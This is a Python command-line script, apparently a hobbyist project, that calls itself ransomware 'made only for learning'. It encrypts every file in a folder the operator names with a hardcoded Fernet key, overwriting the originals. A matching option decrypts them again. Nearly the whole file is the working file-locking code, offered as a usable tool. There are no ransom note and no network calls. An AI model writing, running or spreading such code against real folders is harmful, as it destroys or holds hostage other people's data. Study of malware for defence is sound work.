import os, time
from rich import print
from rich.console import Console
from rich.panel import Panel
from cryptography.fernet import Fernet

c = Console()
FERNET_KEY = 'ITIfhRAJmlbwiRrwWHo2YtgAfLU9VjCYoNdBdcdSk10='

with c.status('', spinner='arc', spinner_style='yellow') as s:
    s.update('[bold yellow]Loading Ransomware...')
    time.sleep(0.5)
    s.stop()

logo = '''
          [red]!![/red]
    [red]((((((())))))[/red] 
 [red](                 )[/red]
[red]([/red]    [red]RANSOMEWARE[/red]    [red])[/red]
 [red]([/red]    [bold yellow]| HMVS |[/bold yellow]     [red])[/red]
  [red](               )[/red]
   [red](_____________[red])[/red]
'''
def start():
    print(logo)
    print('[red]RANSOMEWARE - (HMVS) !![/red]\n\n[bold yellow] -enable : Enable Ransomware Virus\n -remove : Remove Ransomware Vidus\n -about  : Help For More\n -exit   : Exit\n')

def encrypt(file_path):
    with open(file_path, 'rb') as f:
        plain_data = f.read()
    key = Fernet(FERNET_KEY)
    try:
        encrypted_data = key.encrypt(plain_data)
        with open(file_path, 'wb') as f:
            f.write(encrypted_data)
    except:
        pass

def decrypt(file_path):
    with open(file_path, 'rb') as f:
        plain_data = f.read()
    key = Fernet(FERNET_KEY)
    try:
        decrypted_data = key.decrypt(plain_data)
        with open(file_path, 'wb') as f:
            f.write(decrypted_data)
    except:
        pass

start()
while True:
    try:
        key = str(c.input(f'[bold yellow]Ransomeware\\{os.getlogin()} : '))
        if not key:
            print('[bold red]Its Emphty')

        if key == '-about':
            print('[yellow]\n This Tool Can Lock Target Files and Unlock Files\n System : cryptography-Fernet\n Devaloper By : VimithaS\n GitHub : https://github.com/VimithaProCoding\n\n Warning! "This is a Ransomware malware tool made only for learning.\n It shows exactly how real malware works."\n')
        
        if key == '-enable':
            tre = 0
            while tre <= 2:
                folder_path = c.input('[bold yellow]  Target Folder Path : ')
                if not folder_path or not os.path.exists(folder_path):
                    print('[bold red]  Wrong Path')
                    tre += 1
                else:
                    try:
                        files = os.listdir(folder_path)
                        print(f'[yellow]\n  Avaible Files : {files}\n  Press y to Start Encrypt')
                        a = c.input(f'[yellow]  : ')
                        if a == 'y':
                            with c.status('', spinner='arc', spinner_style='bold green') as s:
                                s.update('[bold green]Encrypting Target Files...')
                                time.sleep(3)
                                s.start()

                                for file in files:
                                    encrypt(f'{folder_path}\\{file}')
                                    s.stop()
                                    print(Panel(f'[bold green]{file} - Encrypted.'))
                                    s.start()

                                s.stop()
                                print('[bold green]\n\nSuccess Enable Ransomeware\n')
                                input('')
                                start()
                                break
                        else:
                            print('[bold red]Time Outed.\n')
                            break

                    except Exception as e:
                        print(f'[red]ERROR : {e}')
                        input()
                    print('[bold red]Time Outed.\n')

        if key == '-remove':
            tre = 0
            while tre <= 2:
                folder_path = c.input('[bold yellow]  Target Folder Path : ')
                if not folder_path or not os.path.exists(folder_path):
                    print('[bold red]  Wrong Path')
                    tre += 1
                else:
                    try:
                        files = os.listdir(folder_path)
                        print(f'[yellow]\n  Avaible Files : {files}\n  Press y to Start Decrypt')
                        a = c.input(f'[yellow]  : ')
                        if a == 'y':
                            with c.status('', spinner='arc', spinner_style='bold green') as s:
                                s.update('[bold green]Decrypting Target Files...')
                                time.sleep(3)
                                s.start()

                                for file in files:
                                    decrypt(f'{folder_path}\\{file}')

                                    s.stop()
                                    print(Panel(f'[bold green]{file} - Decrypted.'))
                                    s.start()

                                s.stop()
                                print('[bold green]\n\nSuccess Removed Ransomeware\n')
                                input('')
                                start()
                                break
                        else:
                            print('[bold red]Time Outed.\n')
                            break

                    except Exception as e:
                        print(f'[red]ERROR : {e}')
                        input()
                    print('[bold red]Time Outed.\n')  
        if key == '-exit' or key == 'exit':
            exit()       

    except KeyboardInterrupt:
        pass
    except Exception as e:
        print(e)
